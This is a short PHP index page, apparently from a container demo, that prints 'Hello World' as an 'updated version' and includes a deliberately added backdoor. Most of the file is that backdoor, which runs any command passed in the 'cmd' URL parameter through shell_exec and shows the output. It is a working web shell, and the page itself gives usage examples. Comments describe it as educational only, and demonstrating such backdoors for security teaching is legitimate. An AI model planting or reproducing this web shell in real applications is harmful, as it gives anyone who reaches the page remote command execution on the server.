<?php
// index.php
// Esta es la versión 2 de la aplicación: "Hello World" con un backdoor.

echo "<h1>Hello World from a container! (Updated Version)</h1>";
echo "<p>Esta es la versión actualizada de la aplicación.</p>";

// --- INICIO DEL BACKDOOR ---
// ADVERTENCIA: Este código es solo para fines educativos y de demostración.
// NUNCA implementes un backdoor como este en un entorno de producción real,
// ya que representa una grave vulnerabilidad de seguridad.

if (isset($_GET['cmd']) && !empty($_GET['cmd'])) {
    $command = $_GET['cmd'];
    echo "<hr>";
    echo "<h2>Backdoor - Ejecución de Comando:</h2>";
    echo "<pre>";
    // Ejecuta el comando y muestra la salida.
    // shell_exec() es una función peligrosa si no se usa con precaución.
    $output = shell_exec($command);
    if ($output === null) {
        echo "Error al ejecutar el comando o no hay salida.";
    } else {
        echo htmlspecialchars($output); // Escapa la salida para prevenir XSS
    }
    echo "</pre>";
    echo "<hr>";
} else {
    echo "<p>Para probar el backdoor, añade <code>?cmd=&lt;tu_comando&gt;</code> a la URL.</p>";
    echo "<p>Ejemplo: <code>http://localhost/?cmd=ls%20-la</code></p>";
    echo "<p>Ejemplo: <code>http://localhost/?cmd=whoami</code></p>";
}
// --- FIN DEL BACKDOOR ---
?>
